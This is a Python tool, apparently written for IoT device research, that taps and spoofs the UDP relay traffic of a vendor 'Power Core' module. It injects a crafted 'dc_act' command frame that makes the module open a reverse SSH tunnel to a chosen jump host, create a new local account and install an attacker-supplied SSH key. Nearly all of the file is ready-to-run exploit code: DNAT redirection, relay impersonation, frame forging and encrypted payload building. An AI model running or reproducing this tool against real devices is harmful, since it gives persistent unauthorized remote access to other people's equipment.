#!/usr/bin/env python3
"""Transparent module<->relay UDP tap with a loopback injection control, plus
a `dc_act` frame builder — the "pass-through relay + raw injection" recipe
from docs/EMULATOR_BENCH.md (diagchan section) as a ready-to-run tool.

Why: the module dispatches e2e frames purely from their msct headers when a
frame arrives from its relay session — no `estab`, no app handshake. The
vendor cloud relay, however, consumes `A0="SERVER"` frames itself (that is
the relay's own control marker), so `dc_act` can never cross the real relay:
it must be delivered LOCALLY, from the address the module believes is its
relay. This tool sits in that spot:

  1. Redirect the module's relay traffic to this box (DNAT on the router:
     udp from <module> to <relay-host> dport 1050 -> <this box>:1050; the
     conntrack reply path then makes every packet this tool sends to the
     module appear to come FROM the relay, which is exactly the property the
     injection needs). Running it on the router itself also works.
  2. `tap` forwards everything to the real relay unchanged (the module keeps
     working normally) and records recent module frames.
  3. `dc-act` (or `send`) writes ONE frame raw to the module through the
     control socket; the module's reply is forwarded to the real relay AND
     surfaced via the control `rx` op, where `dc-act` picks it up.

The control socket is TCP, one JSON line per connection, and is interface
compatible with the lce bridge control (app/src/bridge/relay.rs):
  {"op":"state"}          -> tap diagnostics
  {"op":"rx","n":20}      -> recent module frames (b64)
  {"op":"send","b64":...} -> frame written raw to the module

One tap per module (the relay session is per module): for a master/slave
pair run two taps on different ports with per-module DNAT rules.

Frame format (docs/EMULATOR_BENCH.md "e2e command injection"):
  D9 | TLV options [len|0x80 cont][code][value], all but last with 0x80:
  A0 END_ID, A1 GROUP_ID, A2 RECEIVER_ID, A3 AES-IV, B5 APP_ID,
  F6 MSGID, F5 METHOD ("dc_act" ASCII), B7(183) PAYLOAD_CONTENT_TYPE,
  and — to reach the cloudr router instead of usersr — a SECOND A0 with the
  literal "SERVER" appended LAST, with NO F1 proxy option.
Payload: AES-256-CBC/PKCS7(chat_secret, iv) of the DcActReq JSON
  {"h": jump host, "p": jump port, "u": jump user, "rp": reverse port,
   "lp": 0 (0 selects the module's real diag port 59282), "lu": fresh local
   user name, "lk": full authorized_keys line, "t": hours}
Reply: DcActRsp {"__time","cmd","pk"} — authorize pk on the jump host.

Only ever use on hardware you own. Tested against the Power Core module
firmware v2.35.3/v2.35.5 (emulator and live); NOT tested on the PS1 line.
"""
import argparse
import base64
import json
import random
import socket
import string
import sys
import threading
import time

APP_ID = "CXRqKjx2MzSAkdyucR9NDyPiiQR2vQcQ"  # global vendor app constant


def _aes():
    try:
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import pad, unpad
    except ImportError:
        from Cryptodome.Cipher import AES
        from Cryptodome.Util.Padding import pad, unpad
    return AES, pad, unpad


def rand16():
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))


def msgid():
    return ("and_" + "".join(random.choice(string.ascii_letters + string.digits)
                             for _ in range(10)) + str(int(time.time() * 1000)))


def tlv(opts):
    out = b""
    for i, (code, value) in enumerate(opts):
        lead = len(value) | (0x80 if i < len(opts) - 1 else 0)
        out += bytes([lead, code]) + value
    return out


def parse_tlv(frame):
    """(header_byte, [(code, value), ...], payload) or None."""
    if not frame or frame[0] != 0xD9:
        return None
    opts, i = [], 1
    while i < len(frame):
        lead = frame[i]
        if i + 1 >= len(frame):
            return None
        code, ln = frame[i + 1], lead & 0x7F
        i += 2
        if i + ln > len(frame):
            return None
        opts.append((code, frame[i:i + ln]))
        i += ln
        if not lead & 0x80:
            break
    return frame[0], opts, frame[i:]


def build_dc_act(chat_secret, sender, group, device, req):
    """The cloudr-routed dc_act frame: duplicate A0='SERVER' last, no F1."""
    AES, pad, _ = _aes()
    iv = rand16().encode()
    body = json.dumps(req, separators=(",", ":")).encode()
    ct = AES.new(chat_secret.encode(), AES.MODE_CBC, iv).encrypt(pad(body, 16))
    opts = [
        (0xA0, sender.encode()),
        (0xA1, group.encode()),
        (0xA2, device.encode()),
        (0xA3, iv),
        (0xB5, APP_ID.encode()),
        (0xF6, msgid().encode()),
        (0xF5, b"dc_act"),
        (0xB7, b"application/json"),
        (0xA0, b"SERVER"),
    ]
    return bytes([0xD9]) + tlv(opts) + ct


def decrypt_payload(chat_secret, frame):
    """Best-effort decode of a reply frame's payload; None if not ours."""
    AES, _, unpad = _aes()
    parsed = parse_tlv(frame)
    if not parsed:
        return None
    _, opts, payload = parsed
    iv = next((v for c, v in opts if c == 0xA3), None)
    if not iv or not payload:
        return None
    try:
        return unpad(AES.new(chat_secret.encode(), AES.MODE_CBC, iv).decrypt(payload), 16)
    except Exception:
        return None


def control_call(addr, req, timeout=5.0):
    host, port = addr.rsplit(":", 1)
    with socket.create_connection((host, int(port)), timeout=timeout) as s:
        s.sendall(json.dumps(req).encode() + b"\n")
        f = s.makefile("rb")
        return json.loads(f.readline().decode())


# --------------------------------------------------------------------- tap

class Tap:
    def __init__(self, listen, relay, control):
        self.listen = listen          # (host, port) module-facing
        self.relay = relay            # (host, port) real relay
        self.control = control        # (host, port) loopback TCP
        self.module = None            # learned module address
        self.ring = []                # recent module frames (b64)
        self.counts = {"mod_rx": 0, "rel_rx": 0, "injected": 0}
        self.lock = threading.Lock()

    def note(self, frame):
        with self.lock:
            self.ring.append({"t": int(time.time()), "len": len(frame),
                              "b64": base64.b64encode(frame).decode()})
            del self.ring[:-50]

    def run(self):
        mod_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        mod_sock.bind(self.listen)
        rel_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        rel_sock.connect(self.relay)

        def module_leg():
            while True:
                d, a = mod_sock.recvfrom(65535)
                with self.lock:
                    self.module = a
                    self.counts["mod_rx"] += 1
                self.note(d)
                try:
                    rel_sock.send(d)
                except OSError:
                    pass

        def relay_leg():
            while True:
                d = rel_sock.recv(65535)
                with self.lock:
                    self.counts["rel_rx"] += 1
                    m = self.module
                if m:
                    mod_sock.sendto(d, m)

        def ctl_leg():
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind(self.control)
            srv.listen(4)
            while True:
                c, _ = srv.accept()
                try:
                    req = json.loads(c.makefile("rb").readline().decode())
                    op = req.get("op", "")
                    if op == "state":
                        with self.lock:
                            out = {"ok": True, "module": self.module,
                                   "relay": "%s:%d" % self.relay,
                                   "counts": dict(self.counts)}
                    elif op == "rx":
                        n = int(req.get("n", 20))
                        with self.lock:
                            out = {"ok": True, "rx": list(self.ring[-n:])}
                    elif op == "send":
                        frame = base64.b64decode(req["b64"])
                        with self.lock:
                            m = self.module
                        if not m:
                            out = {"ok": False, "error": "no module seen yet"}
                        else:
                            mod_sock.sendto(frame, m)
                            with self.lock:
                                self.counts["injected"] += 1
                            out = {"ok": True, "to": list(m), "len": len(frame)}
                    else:
                        out = {"ok": False, "error": "unknown op %r" % op}
                except Exception as e:  # noqa: BLE001 - report, keep serving
                    out = {"ok": False, "error": str(e)}
                try:
                    c.sendall(json.dumps(out).encode() + b"\n")
                finally:
                    c.close()

        for t in (module_leg, relay_leg, ctl_leg):
            threading.Thread(target=t, daemon=True).start()
        print("tap: %s:%d <-> %s:%d, control %s:%d" %
              (self.listen + self.relay + self.control), flush=True)
        threading.Event().wait()


# ------------------------------------------------------------------ client

def wait_reply(control, msgid_b, chat_secret, timeout):
    """Poll rx for a frame echoing our msgid; return the decoded body."""
    end = time.time() + timeout
    seen = set()
    while time.time() < end:
        try:
            r = control_call(control, {"op": "rx", "n": 20})
        except OSError:
            time.sleep(0.3)
            continue
        for e in r.get("rx", []):
            if e["b64"] in seen:
                continue
            seen.add(e["b64"])
            frame = base64.b64decode(e["b64"])
            if msgid_b not in frame:
                continue
            body = decrypt_payload(chat_secret, frame)
            return frame, body
        time.sleep(0.3)
    return None, None


def parse_hp(s):
    h, p = s.rsplit(":", 1)
    return (h, int(p))


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = ap.add_subparsers(dest="cmd", required=True)

    t = sub.add_parser("tap", help="run the transparent passthrough + control")
    t.add_argument("--listen", type=parse_hp, default=("0.0.0.0", 1050))
    t.add_argument("--relay", type=parse_hp, required=True,
                   help="the REAL relay host:port the module normally uses")
    t.add_argument("--control", type=parse_hp, default=("127.0.0.1", 1052))

    d = sub.add_parser("dc-act", help="build + inject dc_act, print the reply")
    d.add_argument("--control", default="127.0.0.1:1052")
    d.add_argument("--chat-secret", required=True, help="device chat_secret")
    d.add_argument("--sender", required=True, help="your app sender_end_id")
    d.add_argument("--group", required=True, help="your sender_group_id")
    d.add_argument("--device", required=True, help="device end_id (receiver)")
    d.add_argument("--jump-host", required=True)
    d.add_argument("--jump-port", type=int, default=22)
    d.add_argument("--jump-user", required=True)
    d.add_argument("--reverse-port", type=int, required=True)
    d.add_argument("--local-user", required=True,
                   help="FRESH local account name the module may create")
    d.add_argument("--local-key", required=True,
                   help="full 'ssh-ed25519 AAAA...' authorized_keys line")
    d.add_argument("--hours", type=int, default=2)
    d.add_argument("--timeout", type=float, default=10.0)

    s = sub.add_parser("send", help="inject a raw frame file via the control")
    s.add_argument("--control", default="127.0.0.1:1052")
    s.add_argument("--file", required=True)

    r = sub.add_parser("rx", help="dump recent module frames from the control")
    r.add_argument("--control", default="127.0.0.1:1052")
    r.add_argument("--n", type=int, default=20)

    a = ap.parse_args()
    if a.cmd == "tap":
        Tap(a.listen, a.relay, a.control).run()
    elif a.cmd == "dc-act":
        req = {"h": a.jump_host, "p": a.jump_port, "u": a.jump_user,
               "rp": a.reverse_port, "lp": 0, "lu": a.local_user,
               "lk": a.local_key, "t": a.hours}
        frame = build_dc_act(a.chat_secret, a.sender, a.group, a.device, req)
        mid = next(v for c, v in parse_tlv(frame)[1] if c == 0xF6)
        out = control_call(a.control, {"op": "send",
                                       "b64": base64.b64encode(frame).decode()})
        print("send:", json.dumps(out))
        if not out.get("ok"):
            sys.exit(1)
        got, body = wait_reply(a.control, mid, a.chat_secret, a.timeout)
        if got is None:
            print("no reply within %.0fs (check the tap sees module traffic)"
                  % a.timeout)
            sys.exit(2)
        print("reply: %d bytes" % len(got))
        print(body.decode(errors="replace") if body else "(undecryptable)")
    elif a.cmd == "send":
        frame = open(a.file, "rb").read()
        print(json.dumps(control_call(a.control, {
            "op": "send", "b64": base64.b64encode(frame).decode()})))
    elif a.cmd == "rx":
        r = control_call(a.control, {"op": "rx", "n": a.n})
        for e in r.get("rx", []):
            print(time.strftime("%H:%M:%S", time.localtime(e["t"])),
                  e["len"], e["b64"][:60])


if __name__ == "__main__":
    main()
